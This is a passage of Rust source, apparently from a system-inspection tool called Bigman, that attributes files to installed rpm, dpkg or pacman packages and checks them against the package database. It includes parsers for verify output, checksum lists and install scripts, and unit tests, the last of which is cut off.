//! Package attribution: which installed package owns a file, and whether the file
//! still matches what the package installed. Read-only queries of rpm, dpkg and
//! pacman, run as you. Parsers are separate from the commands so fixtures test them.
use super::{Attribution, FileState, PackageDb, PackageScript};
use crate::runner::{self, Cancel};
use anyhow::{bail, Result};
use std::{
    collections::{BTreeMap, BTreeSet},
    path::{Path, PathBuf},
    process::Command,
};

/// Arguments per command, well under ARG_MAX.
const CHUNK: usize = 200;
const TIMEOUT: u64 = 120;

fn run(program: &str, args: &[&str], paths: &[String], stop: &Cancel) -> Result<runner::Output> {
    let out = runner::run(Command::new(program).args(args).args(paths), TIMEOUT, stop)?;
    if out.interrupted || out.truncated {
        bail!("{program} did not finish: {}", out.stderr.trim());
    }
    Ok(out)
}

fn text(paths: &[PathBuf]) -> Vec<String> {
    paths
        .iter()
        .map(|p| p.to_string_lossy().into_owned())
        .collect()
}

/// rpm and `dpkg --verify` share a nine-column flag field: S M 5 D L U G T P.
/// A `?` means the test could not run (usually an unreadable file).
pub fn verify_flags(flags: &str) -> (Vec<String>, bool) {
    const NAMES: [&str; 9] = [
        "size",
        "mode",
        "content",
        "device",
        "link target",
        "owner",
        "group",
        "mtime",
        "capabilities",
    ];
    let mut changes = vec![];
    let mut unknown = false;
    for (c, name) in flags.chars().zip(NAMES) {
        match c {
            '.' => {}
            '?' => unknown = true,
            // A new modification time alone is not a change to what the file says.
            _ if name == "mtime" => {}
            _ => changes.push(name.to_string()),
        }
    }
    (changes, unknown)
}

/// One line of `rpm -V` or `dpkg --verify`: `S.5....T.  c /etc/pam.d/sudo`,
/// or `missing   c /etc/foo (Permission denied)`.
pub fn parse_verify_line(line: &str) -> Option<(PathBuf, bool, FileState)> {
    let (flags, rest) = line.split_once(' ')?;
    let rest = rest.trim_start();
    let (config, rest) = match rest.split_once(' ') {
        Some((marker, path)) if marker.len() == 1 && "cdglr".contains(marker) => {
            (marker == "c", path.trim_start())
        }
        _ => (false, rest),
    };
    if flags == "missing" {
        let (path, reason) = match rest.split_once(" (") {
            Some((path, reason)) => (path, reason.trim_end_matches(')')),
            None => (rest, ""),
        };
        let state = if reason.is_empty() {
            FileState::Modified {
                changes: vec!["missing".into()],
            }
        } else {
            FileState::Unverifiable {
                detail: reason.into(),
            }
        };
        return Some((PathBuf::from(path), config, state));
    }
    if flags.len() != 9 || !rest.starts_with('/') {
        return None;
    }
    let (changes, unknown) = verify_flags(flags);
    let state = if !changes.is_empty() {
        FileState::Modified { changes }
    } else if unknown {
        FileState::Unverifiable {
            detail: "Could not be read to compare with the package".into(),
        }
    } else {
        FileState::Verified
    };
    Some((PathBuf::from(rest), config, state))
}

/// Applies verify output to attributions that start as `Verified`.
fn apply_verify(out: &str, attributions: &mut BTreeMap<PathBuf, Attribution>) {
    for (path, config, state) in out.lines().filter_map(parse_verify_line) {
        if let Some(a) = attributions.get_mut(&path) {
            a.config |= config;
            a.state = state;
        }
    }
}

fn mark_config<'a>(
    paths: impl Iterator<Item = &'a str>,
    attributions: &mut BTreeMap<PathBuf, Attribution>,
) {
    for path in paths {
        if let Some(a) = attributions.get_mut(Path::new(path.trim())) {
            a.config = true;
        }
    }
}

fn owned(package: String) -> Attribution {
    Attribution {
        package: Some(package),
        config: false,
        state: FileState::Verified,
    }
}

fn unowned() -> Attribution {
    Attribution {
        package: None,
        config: false,
        state: FileState::Unowned,
    }
}

/// What `rpm -q` is asked for a package's scripts: the install scriptlets,
/// and the triggers and file triggers, which run as root just the same when
/// another package or a path changes.
const RPM_SCRIPTS_ARGS: [&str; 4] = ["-q", "--scripts", "--triggers", "--filetriggers"];

/// `rpm -q --scripts --triggers --filetriggers` output: headers like
/// `postinstall scriptlet (using /bin/sh):`, `preinstall program: /bin/sh` or
/// `triggerin scriptlet (using /bin/sh) -- glibc`, each followed by the
/// script text. A trigger's phase keeps its condition, so two triggers of one
/// kind are two scripts.
pub fn parse_rpm_scripts(package: &str, out: &str) -> Vec<PackageScript> {
    let header = regex::Regex::new(
        r"^([a-z]+) (?:scriptlet \(using ([^)]+)\)(?::| -- (.*))|program: (.+))$",
    )
    .expect("valid regex");
    let mut scripts: Vec<PackageScript> = vec![];
    for line in out.lines() {
        if let Some(c) = header.captures(line) {
            let phase = match c.get(3) {
                Some(condition) => format!("{} -- {}", &c[1], condition.as_str()),
                None => c[1].to_string(),
            };
            scripts.push(PackageScript {
                package: package.into(),
                phase,
                interpreter: c.get(2).or(c.get(4)).map_or("", |m| m.as_str()).into(),
                text: String::new(),
            });
        } else if let Some(current) = scripts.last_mut() {
            current.text.push_str(line);
            current.text.push('\n');
        }
    }
    for s in &mut scripts {
        s.text = s.text.trim_end().to_string();
    }
    // A "program:" header with no body runs the interpreter alone; nothing to read.
    scripts.retain(|s| !s.text.is_empty());
    scripts
}

/// Owners of each path in one `rpm -qf` call. rpm prints one line per owner
/// (several for a file shared by multilib packages) and names nothing, so an
/// existing file no package owns goes after each path: its "file … is not owned"
/// line marks where that path's answer ends.
fn rpm_owners(paths: &[PathBuf], stop: &Cancel) -> Result<Vec<(PathBuf, Option<String>)>> {
    let marker = tempfile::NamedTempFile::new()?;
    let marker_line = format!(
        "file {} is not owned by any package",
        marker.path().display()
    );
    let mut args = vec![];
    for p in paths {
        args.push(p.to_string_lossy().into_owned());
        args.push(marker.path().to_string_lossy().into_owned());
    }
    let out = run("rpm", &["-qf", "--qf", "%{NAME}-%{EVR}\\n"], &args, stop)?;
    let answers = parse_rpm_owner_runs(&out.stdout, &marker_line);
    if answers.len() != paths.len() {
        bail!(
            "rpm answered {} of {} ownership queries",
            answers.len(),
            paths.len()
        );
    }
    Ok(paths.iter().cloned().zip(answers).collect())
}

/// Splits `rpm -qf` output at each marker line; the first owner of each run is kept.
pub fn parse_rpm_owner_runs(out: &str, marker: &str) -> Vec<Option<String>> {
    let mut answers = vec![];
    let mut current: Option<String> = None;
    for line in out.lines() {
        if line == marker {
            answers.push(current.take());
        } else if current.is_none() && !line.starts_with("file ") && !line.is_empty() {
            current = Some(line.to_string());
        }
    }
    answers
}

/// Packages per file-list query: large packages list thousands of files, and the
/// runner keeps at most 2 MiB of output.
const FILE_CHUNK: usize = 32;

/// The database's own digests, modes and owners for `wanted` paths: a read, unlike
/// `rpm -V`, which re-hashes every file of every package. A batch whose listing
/// outgrows the runner's output limit is split in half.
fn rpm_files(
    names: &[String],
    wanted: &BTreeSet<PathBuf>,
    stop: &Cancel,
) -> Result<BTreeMap<PathBuf, RpmFile>> {
    let out = runner::run(
        Command::new("rpm")
            .args(["-q", "--qf", RPM_FILES])
            .args(names),
        TIMEOUT,
        stop,
    )?;
    if out.truncated && !out.interrupted && names.len() > 1 {
        let (left, right) = names.split_at(names.len() / 2);
        let mut files = rpm_files(left, wanted, stop)?;
        files.extend(rpm_files(right, wanted, stop)?);
        return Ok(files);
    }
    if !out.ok() {
        bail!("rpm could not list package files: {}", out.stderr.trim());
    }
    Ok(parse_rpm_files(&out.stdout)
        .into_iter()
        .filter(|(p, _)| wanted.contains(p))
        .collect())
}

/// rpm's PGPHASHALGO number for SHA-256.
const SHA256: u32 = 8;

/// One line per file of each queried package; scalar tags repeat on every line.
const RPM_FILES: &str = "[%{=NAME}-%{=EVR}\\t%{=FILEDIGESTALGO}\\t%{FILENAMES}\\t%{FILEDIGESTS}\\t%{FILEMODES:octal}\\t%{FILEUSERNAME}\\t%{FILEGROUPNAME}\\t%{FILELINKTOS}\\t%{FILEFLAGS:fflags}\\t%{FILEVERIFYFLAGS}\\n]";

/// rpm's verify flags (RPMVERIFY_*): a package marks a file `%verify(not md5
/// size mtime)` when it rewrites the file itself, and `rpm -V` then skips those
/// comparisons. tuned's /etc/modprobe.d/tuned.conf is one.
const VERIFY_DIGEST: u32 = 1 << 0;
const VERIFY_SIZE: u32 = 1 << 1;
const VERIFY_LINK: u32 = 1 << 2;
const VERIFY_USER: u32 = 1 << 3;
const VERIFY_GROUP: u32 = 1 << 4;
const VERIFY_MODE: u32 = 1 << 6;

/// What the rpm database says a file should be.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RpmFile {
    pub package: String,
    pub algo: u32,
    pub digest: String,
    pub mode: u32,
    pub user: String,
    pub group: String,
    pub link: String,
    pub config: bool,
    /// Created at runtime, so there is no content to compare.
    pub ghost: bool,
    /// Which comparisons the package asks for (`VERIFY_*` bits); all of them
    /// unless it says otherwise.
    pub verify: u32,
}

pub fn parse_rpm_files(out: &str) -> BTreeMap<PathBuf, RpmFile> {
    out.lines()
        .filter_map(|line| {
            let f: Vec<&str> = line.split('\t').collect();
            let (verify, f) = match f.as_slice() {
                [rest @ .., verify] if rest.len() == 9 => {
                    (verify.parse().unwrap_or(u32::MAX), rest)
                }
                rest => (u32::MAX, rest),
            };
            let [package, algo, path, digest, mode, user, group, link, flags] = f else {
                return None;
            };
            Some((
                PathBuf::from(path),
                RpmFile {
                    package: (*package).into(),
                    algo: algo.parse().unwrap_or(0),
                    digest: (*digest).into(),
                    mode: u32::from_str_radix(mode, 8).unwrap_or(0),
                    user: (*user).into(),
                    group: (*group).into(),
                    link: (*link).into(),
                    config: flags.contains('c'),
                    ghost: flags.contains('g'),
                    verify,
                },
            ))
        })
        .collect()
}

/// The file as it is on disk now.
pub struct Actual {
    pub exists: bool,
    pub mode: u32,
    pub user: String,
    pub group: String,
    /// SHA-256 of the content; `Err` when it cannot be read as you.
    pub digest: std::result::Result<String, String>,
    pub link: Option<String>,
}

fn account_name(id: u32, group: bool) -> String {
    let name = unsafe {
        if group {
            let g = libc::getgrgid(id);
            (!g.is_null()).then(|| {
                std::ffi::CStr::from_ptr((*g).gr_name)
                    .to_string_lossy()
                    .into_owned()
            })
        } else {
            let u = libc::getpwuid(id);
            (!u.is_null()).then(|| {
                std::ffi::CStr::from_ptr((*u).pw_name)
                    .to_string_lossy()
                    .into_owned()
            })
        }
    };
    name.unwrap_or_else(|| id.to_string())
}

impl Actual {
    pub fn read(path: &Path) -> Actual {
        use std::os::unix::fs::{MetadataExt, PermissionsExt};
        let Ok(meta) = path.symlink_metadata() else {
            return Actual {
                exists: false,
                mode: 0,
                user: String::new(),
                group: String::new(),
                digest: Err(String::new()),
                link: None,
            };
        };
        let link = meta.file_type().is_symlink().then(|| {
            std::fs::read_link(path)
                .map(|t| t.to_string_lossy().into_owned())
                .unwrap_or_default()
        });
        let digest = if link.is_some() || meta.is_dir() {
            Ok(String::new())
        } else {
            crate::store::read_file(path, 64 * 1024 * 1024)
                .map(|b| crate::store::digest(&b))
                .map_err(|e| format!("{e:#}"))
        };
        Actual {
            exists: true,
            mode: meta.permissions().mode(),
            user: account_name(meta.uid(), false),
            group: account_name(meta.gid(), true),
            digest,
            link,
        }
    }
}

/// Compares a file with its rpm record the way `rpm -V` does, minus mtime, and
/// only in the ways the package asks for.
pub fn rpm_state(actual: &Actual, expected: &RpmFile) -> FileState {
    let checks = |bit: u32| expected.verify & bit != 0;
    if !actual.exists {
        return if expected.ghost {
            FileState::Verified
        } else {
            FileState::Modified {
                changes: vec!["missing".into()],
            }
        };
    }
    let mut changes = vec![];
    if checks(VERIFY_MODE)
        && (actual.mode & 0o7777 != expected.mode & 0o7777
            || actual.mode & 0o170000 != expected.mode & 0o170000)
    {
        changes.push("mode".to_string());
    }
    if checks(VERIFY_USER) && actual.user != expected.user {
        changes.push("owner".into());
    }
    if checks(VERIFY_GROUP) && actual.group != expected.group {
        changes.push("group".into());
    }
    match (&actual.link, expected.link.is_empty()) {
        (Some(target), false) if checks(VERIFY_LINK) && *target != expected.link => {
            changes.push("link target".into())
        }
        _ => {}
    }
    // A content digest stands for size too; a package that turns off both
    // rewrites the file itself.
    let content = !expected.ghost
        && !expected.digest.is_empty()
        && (checks(VERIFY_DIGEST) || checks(VERIFY_SIZE));
    let unreadable = match &actual.digest {
        Ok(d) if content && *d != expected.digest => {
            changes.push("content".into());
            None
        }
        Err(e) if content => Some(e.clone()),
        _ => None,
    };
    if !changes.is_empty() {
        return FileState::Modified { changes };
    }
    match unreadable {
        Some(detail) => FileState::Unverifiable { detail },
        None => FileState::Verified,
    }
}

#[derive(Default)]
pub struct Rpm;

impl PackageDb for Rpm {
    fn manager(&self) -> &'static str {
        "rpm"
    }

    fn attribute(
        &self,
        paths: &[PathBuf],
        stop: &Cancel,
    ) -> Result<BTreeMap<PathBuf, Attribution>> {
        let mut result = BTreeMap::new();
        let mut packages = BTreeSet::new();
        for chunk in paths.chunks(CHUNK) {
            for (path, package) in rpm_owners(chunk, stop)? {
                if let Some(package) = &package {
                    packages.insert(package.clone());
                }
                result.insert(path, package.map_or_else(unowned, owned));
            }
        }
        let names: Vec<String> = packages.into_iter().collect();
        let wanted: BTreeSet<PathBuf> = result.keys().cloned().collect();
        let mut files = BTreeMap::new();
        for chunk in names.chunks(FILE_CHUNK) {
            files.extend(rpm_files(chunk, &wanted, stop)?);
        }
        let mut legacy = BTreeSet::new();
        for (path, a) in result.iter_mut().filter(|(_, a)| a.package.is_some()) {
            // Never assume a match: an owned file the database does not list is unverified.
            let Some(expected) = files.get(path) else {
                a.state = FileState::Unverifiable {
                    detail: "Not listed in the package database".into(),
                };
                continue;
            };
            a.config = expected.config;
            if expected.algo != SHA256 {
                legacy.insert(expected.package.clone());
                continue;
            }
            a.state = rpm_state(&Actual::read(path), expected);
        }
        // Packages hashed with something other than SHA-256 are checked by rpm itself.
        let legacy: Vec<String> = legacy.into_iter().collect();
        for chunk in legacy.chunks(CHUNK) {
            let out = run("rpm", &["-V", "--nodeps", "--noscripts"], chunk, stop)?;
            apply_verify(&out.stdout, &mut result);
        }
        Ok(result)
    }

    fn files(&self, package: &str, stop: &Cancel) -> Result<Vec<PathBuf>> {
        let out = run("rpm", &["-ql"], &[package.into()], stop)?;
        if out.code != Some(0) {
            bail!("rpm could not list {package}: {}", out.stdout.trim());
        }
        Ok(out
            .stdout
            .lines()
            .filter(|l| l.starts_with('/'))
            .map(PathBuf::from)
            .collect())
    }

    fn scripts(&self, package: &str, stop: &Cancel) -> Result<Vec<PackageScript>> {
        let out = run("rpm", &RPM_SCRIPTS_ARGS, &[package.into()], stop)?;
        if out.code != Some(0) {
            bail!(
                "rpm could not read the scripts of {package}: {}",
                out.stdout.trim()
            );
        }
        Ok(parse_rpm_scripts(package, &out.stdout))
    }
}

/// `dpkg -S` output: `sudo: /etc/pam.d/sudo` (several packages are comma-separated).
pub fn parse_dpkg_search(out: &str) -> BTreeMap<PathBuf, String> {
    out.lines()
        .filter_map(|l| l.split_once(": "))
        .filter(|(_, path)| path.starts_with('/'))
        .map(|(packages, path)| {
            let first = packages.split(", ").next().unwrap_or(packages);
            (
                PathBuf::from(path),
                first.split(':').next().unwrap_or(first).to_string(),
            )
        })
        .collect()
}

#[derive(Default)]
pub struct Dpkg;

impl Dpkg {
    fn info(package: &str) -> PathBuf {
        Path::new("/var/lib/dpkg/info").join(package)
    }
}

impl PackageDb for Dpkg {
    fn manager(&self) -> &'static str {
        "dpkg"
    }

    fn attribute(
        &self,
        paths: &[PathBuf],
        stop: &Cancel,
    ) -> Result<BTreeMap<PathBuf, Attribution>> {
        let mut result: BTreeMap<PathBuf, Attribution> =
            paths.iter().map(|p| (p.clone(), unowned())).collect();
        let mut packages = BTreeSet::new();
        for chunk in paths.chunks(CHUNK) {
            // dpkg -S exits 1 when some paths are unowned; the found ones are still printed.
            let out = run("dpkg", &["-S"], &text(chunk), stop)?;
            for (path, package) in parse_dpkg_search(&out.stdout) {
                if let Some(a) = result.get_mut(&path) {
                    packages.insert(package.clone());
                    *a = owned(package);
                }
            }
        }
        let names: Vec<String> = packages.into_iter().collect();
        for chunk in names.chunks(CHUNK) {
            let out = run("dpkg", &["--verify"], chunk, stop)?;
            apply_verify(&out.stdout, &mut result);
        }
        for package in &names {
            if let Ok(bytes) = crate::store::read_file(
                &Self::info(&format!("{package}.conffiles")),
                crate::store::MAX_INPUT,
            ) {
                mark_config(String::from_utf8_lossy(&bytes).lines(), &mut result);
            }
        }
        Ok(result)
    }

    fn files(&self, package: &str, stop: &Cancel) -> Result<Vec<PathBuf>> {
        let out = run("dpkg", &["-L"], &[package.into()], stop)?;
        if out.code != Some(0) {
            bail!("dpkg could not list {package}: {}", out.stderr.trim());
        }
        Ok(out
            .stdout
            .lines()
            .filter(|l| l.starts_with('/'))
            .map(PathBuf::from)
            .collect())
    }

    fn scripts(&self, package: &str, _stop: &Cancel) -> Result<Vec<PackageScript>> {
        let mut scripts = vec![];
        for phase in [
            "preinst", "postinst", "prerm", "postrm", "config", "triggers",
        ] {
            let path = Self::info(&format!("{package}.{phase}"));
            let Ok(bytes) = crate::store::read_file(&path, crate::store::MAX_INPUT) else {
                continue;
            };
            let text = String::from_utf8_lossy(&bytes).into_owned();
            let interpreter = text
                .lines()
                .next()
                .and_then(|l| l.strip_prefix("#!"))
                .unwrap_or("")
                .trim()
                .to_string();
            scripts.push(PackageScript {
                package: package.into(),
                phase: phase.into(),
                interpreter,
                text,
            });
        }
        Ok(scripts)
    }
}

/// `pacman -Qo` output: `/etc/pam.d/sudo is owned by sudo 1.9.17-1`.
pub fn parse_pacman_owners(out: &str) -> BTreeMap<PathBuf, String> {
    out.lines()
        .filter_map(|l| l.split_once(" is owned by "))
        .map(|(path, owner)| (PathBuf::from(path), owner.replacen(' ', "-", 1)))
        .collect()
}

/// `pacman -Qkk` warnings: `warning: sudo: /etc/pam.d/sudo (SHA256 checksum mismatch)`.
pub fn parse_pacman_check(out: &str) -> BTreeMap<PathBuf, FileState> {
    let mut states: BTreeMap<PathBuf, Vec<String>> = BTreeMap::new();
    let mut unreadable: BTreeMap<PathBuf, String> = BTreeMap::new();
    for line in out.lines() {
        let Some(rest) = line.strip_prefix("warning: ") else {
            continue;
        };
        let Some((_, rest)) = rest.split_once(": ") else {
            continue;
        };
        let Some((path, reason)) = rest.rsplit_once(" (") else {
            continue;
        };
        let reason = reason.trim_end_matches(')');
        let change = match reason {
            r if r.contains("checksum mismatch") || r.contains("Size mismatch") => "content",
            r if r.contains("Permissions mismatch") => "mode",
            r if r.contains("UID mismatch") => "owner",
            r if r.contains("GID mismatch") => "group",
            r if r.contains("Symlink path mismatch") => "link target",
            r if r.contains("No such file") => "missing",
            r if r.contains("Modification time mismatch") => continue,
            r => {
                unreadable.insert(PathBuf::from(path), r.to_string());
                continue;
            }
        };
        let list = states.entry(PathBuf::from(path)).or_default();
        if !list.iter().any(|c| c == change) {
            list.push(change.into());
        }
    }
    let mut out: BTreeMap<PathBuf, FileState> = unreadable
        .into_iter()
        .map(|(p, detail)| (p, FileState::Unverifiable { detail }))
        .collect();
    out.extend(
        states
            .into_iter()
            .map(|(p, changes)| (p, FileState::Modified { changes })),
    );
    out
}

#[derive(Default)]
pub struct Pacman;

impl PackageDb for Pacman {
    fn manager(&self) -> &'static str {
        "pacman"
    }

    fn attribute(
        &self,
        paths: &[PathBuf],
        stop: &Cancel,
    ) -> Result<BTreeMap<PathBuf, Attribution>> {
        let mut result: BTreeMap<PathBuf, Attribution> =
            paths.iter().map(|p| (p.clone(), unowned())).collect();
        let mut packages = BTreeSet::new();
        for chunk in paths.chunks(CHUNK) {
            let out = run("pacman", &["-Qo"], &text(chunk), stop)?;
            for (path, package) in parse_pacman_owners(&out.stdout) {
                if let Some(a) = result.get_mut(&path) {
                    packages.insert(
                        package
                            .rsplitn(3, '-')
                            .last()
                            .unwrap_or(&package)
                            .to_string(),
                    );
                    *a = owned(package);
                }
            }
        }
        let names: Vec<String> = packages.into_iter().collect();
        for chunk in names.chunks(CHUNK) {
            let out = run("pacman", &["-Qkk"], chunk, stop)?;
            for (path, state) in parse_pacman_check(&format!("{}\n{}", out.stdout, out.stderr)) {
                if let Some(a) = result.get_mut(&path) {
                    a.state = state;
                }
            }
        }
        // pacman's backup (configuration) marks live in the local database; not read yet.
        Ok(result)
    }

    fn files(&self, package: &str, stop: &Cancel) -> Result<Vec<PathBuf>> {
        let out = run("pacman", &["-Qlq"], &[package.into()], stop)?;
        if out.code != Some(0) {
            bail!("pacman could not list {package}: {}", out.stderr.trim());
        }
        Ok(out
            .stdout
            .lines()
            .filter(|l| !l.ends_with('/'))
            .map(PathBuf::from)
            .collect())
    }

    fn scripts(&self, package: &str, stop: &Cancel) -> Result<Vec<PackageScript>> {
        let out = run("pacman", &["-Q"], &[package.into()], stop)?;
        let Some(version) = out.stdout.split_whitespace().nth(1) else {
            bail!("pacman does not know {package}");
        };
        let install = Path::new("/var/lib/pacman/local")
            .join(format!("{package}-{version}"))
            .join("install");
        let Ok(bytes) = crate::store::read_file(&install, crate::store::MAX_INPUT) else {
            return Ok(vec![]);
        };
        Ok(vec![PackageScript {
            package: package.into(),
            phase: "install".into(),
            interpreter: "/bin/sh".into(),
            text: String::from_utf8_lossy(&bytes).into_owned(),
        }])
    }
}

/// The package database of this system, if it has one Bigman reads.
pub fn package_db() -> Option<Box<dyn PackageDb>> {
    let has = runner::available;
    if has("rpm")
        && (Path::new("/var/lib/rpm").exists() || Path::new("/usr/lib/sysimage/rpm").exists())
    {
        return Some(Box::new(Rpm));
    }
    if has("dpkg") && Path::new("/var/lib/dpkg/status").exists() {
        return Some(Box::new(Dpkg));
    }
    if has("pacman") && Path::new("/var/lib/pacman/local").exists() {
        return Some(Box::new(Pacman));
    }
    None
}

/// The other name of a path on a system whose /bin, /sbin and /lib are links
/// into /usr: packages may list either.
fn merged_usr_twin(path: &Path) -> Option<PathBuf> {
    let text = path.to_str()?;
    let top = |p: &str| {
        ["/bin/", "/sbin/", "/lib/", "/lib64/"]
            .iter()
            .any(|d| p.starts_with(d))
    };
    match text.strip_prefix("/usr") {
        Some(rest) if top(rest) => Some(rest.into()),
        _ if top(text) => Some(format!("/usr{text}").into()),
        _ => None,
    }
}

fn dpkg_owners(paths: &[PathBuf], stop: &Cancel) -> Result<BTreeMap<PathBuf, String>> {
    let mut owners = BTreeMap::new();
    for chunk in paths.chunks(CHUNK / 2) {
        let mut asked = text(chunk);
        asked.extend(text(
            &chunk
                .iter()
                .filter_map(|p| merged_usr_twin(p))
                .collect::<Vec<_>>(),
        ));
        // Exits 1 when some paths are unowned; the found ones are still printed.
        let out = run("dpkg", &["-S"], &asked, stop)?;
        let found = parse_dpkg_search(&out.stdout);
        for p in chunk {
            let package = found
                .get(p)
                .or_else(|| found.get(&merged_usr_twin(p).unwrap_or_default()));
            if let Some(package) = package {
                owners.insert(p.clone(), package.clone());
            }
        }
    }
    Ok(owners)
}

/// The installed package that owns each path, for the paths one owns. A
/// lookup only: nothing is compared with the package. None on a system whose
/// package database Bigman does not read.
pub fn owners(paths: &[PathBuf], stop: &Cancel) -> Result<Option<BTreeMap<PathBuf, String>>> {
    let Some(db) = package_db() else {
        return Ok(None);
    };
    if paths.is_empty() {
        return Ok(Some(BTreeMap::new()));
    }
    Ok(Some(match db.manager() {
        "dpkg" => dpkg_owners(paths, stop)?,
        "rpm" => {
            let mut owners = BTreeMap::new();
            for chunk in paths.chunks(CHUNK) {
                owners.extend(
                    rpm_owners(chunk, stop)?
                        .into_iter()
                        .filter_map(|(p, o)| Some((p, o?))),
                );
            }
            owners
        }
        _ => {
            let mut owners = BTreeMap::new();
            for chunk in paths.chunks(CHUNK) {
                let out = run("pacman", &["-Qo"], &text(chunk), stop)?;
                owners.extend(parse_pacman_owners(&out.stdout));
            }
            owners
        }
    }))
}

/// Paths and MD5 sums out of `dpkg-query -W -f '${Conffiles}\n'`
/// (` /etc/pam.d/sudo 0123… [obsolete]`) or a package's md5sums file
/// (`0123…  usr/bin/x`).
pub fn parse_md5_list(text: &str) -> BTreeMap<PathBuf, String> {
    let sum = |s: &str| s.len() == 32 && s.bytes().all(|b| b.is_ascii_hexdigit());
    text.lines()
        .filter_map(|line| {
            if let Some((first, rest)) = line.split_once("  ").filter(|(f, _)| sum(f)) {
                return Some((Path::new("/").join(rest), first.to_string()));
            }
            let mut fields = line.trim().rsplit(' ');
            let mut last = fields.next()?;
            if last == "obsolete" || last == "remove-on-upgrade" {
                last = fields.next()?;
            }
            let path = line.trim().split_once(&format!(" {last}"))?.0;
            (sum(last) && path.starts_with('/')).then(|| (path.into(), last.to_string()))
        })
        .collect()
}

/// Whether each of a few files is what an installed package put there. On
/// Debian and Ubuntu this hashes only the files asked about, where
/// `PackageDb::attribute` runs `dpkg --verify`, which hashes every file of
/// every package involved: too much for a small server.
pub fn matches_package(
    paths: &[PathBuf],
    stop: &Cancel,
) -> Result<Option<BTreeMap<PathBuf, Attribution>>> {
    let Some(db) = package_db() else {
        return Ok(None);
    };
    if paths.is_empty() {
        return Ok(Some(BTreeMap::new()));
    }
    if db.manager() != "dpkg" {
        return db.attribute(paths, stop).map(Some);
    }
    let owners = dpkg_owners(paths, stop)?;
    let packages: Vec<String> = owners
        .values()
        .cloned()
        .collect::<BTreeSet<_>>()
        .into_iter()
        .collect();
    let mut conffiles = BTreeMap::new();
    let mut sums = BTreeMap::new();
    if !packages.is_empty() {
        let out = run(
            "dpkg-query",
            &["-W", "-f", "${Conffiles}\n"],
            &packages,
            stop,
        )?;
        conffiles = parse_md5_list(&out.stdout);
        let arch = match std::env::consts::ARCH {
            "x86_64" => "amd64",
            "aarch64" => "arm64",
            other => other,
        };
        for package in &packages {
            for name in [
                format!("{package}.md5sums"),
                format!("{package}:{arch}.md5sums"),
            ] {
                if let Ok(bytes) =
                    crate::store::read_file(&Dpkg::info(&name), crate::store::MAX_INPUT)
                {
                    sums.extend(parse_md5_list(&String::from_utf8_lossy(&bytes)));
                }
            }
        }
    }
    let expected = |p: &Path| {
        conffiles
            .get(p)
            .or_else(|| sums.get(p))
            .or_else(|| sums.get(&merged_usr_twin(p)?))
            .cloned()
    };
    let known: Vec<PathBuf> = paths
        .iter()
        .filter(|p| expected(p).is_some())
        .cloned()
        .collect();
    let mut actual = BTreeMap::new();
    for chunk in known.chunks(CHUNK) {
        let out = run("md5sum", &["--"], &text(chunk), stop)?;
        actual.extend(parse_md5_list(&out.stdout));
    }
    Ok(Some(
        paths
            .iter()
            .map(|p| {
                let Some(package) = owners.get(p) else {
                    return (p.clone(), unowned());
                };
                let state = match (expected(p), actual.get(p)) {
                    (Some(e), Some(a)) if e == *a => FileState::Verified,
                    (Some(_), Some(_)) => FileState::Modified {
                        changes: vec!["content".into()],
                    },
                    _ => FileState::Unverifiable {
                        detail: "The package records no checksum for it".into(),
                    },
                };
                (
                    p.clone(),
                    Attribution {
                        package: Some(package.clone()),
                        config: conffiles.contains_key(p),
                        state,
                    },
                )
            })
            .collect(),
    ))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn reads_md5_lists_and_merged_usr_names() {
        let sum = "d41d8cd98f00b204e9800998ecf8427e";
        let list = parse_md5_list(&format!(
            "{sum}  usr/lib/systemd/system/cron.service\n /etc/pam.d/sudo {sum}\n /etc/old file {sum} obsolete\nnot a line\n"
        ));
        assert_eq!(
            list.keys().map(|p| p.to_str().unwrap()).collect::<Vec<_>>(),
            [
                "/etc/old file",
                "/etc/pam.d/sudo",
                "/usr/lib/systemd/system/cron.service"
            ]
        );
        let twin = |p: &str| merged_usr_twin(Path::new(p)).map(|p| p.display().to_string());
        assert_eq!(twin("/usr/bin/x").as_deref(), Some("/bin/x"));
        assert_eq!(
            twin("/lib/systemd/y").as_deref(),
            Some("/usr/lib/systemd/y")
        );
        assert_eq!(twin("/usr/share/z"), None);
        assert_eq!(twin("/etc/passwd"), None);
    }

    #[test]
    fn reads_rpm_and_dpkg_verify_lines() {
        // Real lines from Fedora 44 as an ordinary user.
        assert_eq!(
            parse_verify_line("..?......  c /etc/sudoers"),
            Some((
                "/etc/sudoers".into(),
                true,
                FileState::Unverifiable {
                    detail: "Could not be read to compare with the package".into()
                }
            ))
        );
        assert_eq!(
            parse_verify_line("S.5....T.  c /etc/pam.d/sudo"),
            Some((
                "/etc/pam.d/sudo".into(),
                true,
                FileState::Modified {
                    changes: vec!["size".into(), "content".into()]
                }
            ))
        );
        assert_eq!(
            parse_verify_line(".......T.    /usr/bin/sudo").map(|v| v.2),
            Some(FileState::Verified)
        );
        assert_eq!(
            parse_verify_line("missing     /var/db/sudo/lectured (Permission denied)").map(|v| v.2),
            Some(FileState::Unverifiable {
                detail: "Permission denied".into()
            })
        );
        assert_eq!(
            parse_verify_line("missing   c /etc/sudo.conf").map(|v| v.2),
            Some(FileState::Modified {
                changes: vec!["missing".into()]
            })
        );
        // dpkg --verify shares the format.
        assert_eq!(
            parse_verify_line("??5?????? c /etc/pam.d/common-auth").map(|v| v.2),
            Some(FileState::Modified {
                changes: vec!["content".into()]
            })
        );
    }

    #[test]
    fn compares_files_with_the_rpm_database() {
        let files = parse_rpm_files("sudo-1.9.17-10.p2.fc44\t8\t/etc/pam.d/sudo\tfb76\t100644\troot\troot\t\tcn\nsudo-1.9.17-10.p2.fc44\t8\t/run/sudo\t\t40711\troot\troot\t\tg\n");
        let pam = &files[Path::new("/etc/pam.d/sudo")];
        assert!(pam.config && !pam.ghost && pam.mode == 0o100644);
        let on_disk = |digest: &str, mode: u32| Actual {
            exists: true,
            mode,
            user: "root".into(),
            group: "root".into(),
            digest: Ok(digest.into()),
            link: None,
        };
        assert_eq!(
            rpm_state(&on_disk("fb76", 0o100644), pam),
            FileState::Verified
        );
        assert_eq!(
            rpm_state(&on_disk("0000", 0o100644), pam),
            FileState::Modified {
                changes: vec!["content".into()]
            }
        );
        assert_eq!(
            rpm_state(&on_disk("fb76", 0o100666), pam),
            FileState::Modified {
                changes: vec!["mode".into()]
            }
        );
        let unreadable = Actual {
            digest: Err("Permission denied".into()),
            ..on_disk("", 0o100644)
        };
        assert_eq!(
            rpm_state(&unreadable, pam),
            FileState::Unverifiable {
                detail: "Permission denied".into()
            }
        );
        let gone = Actual {
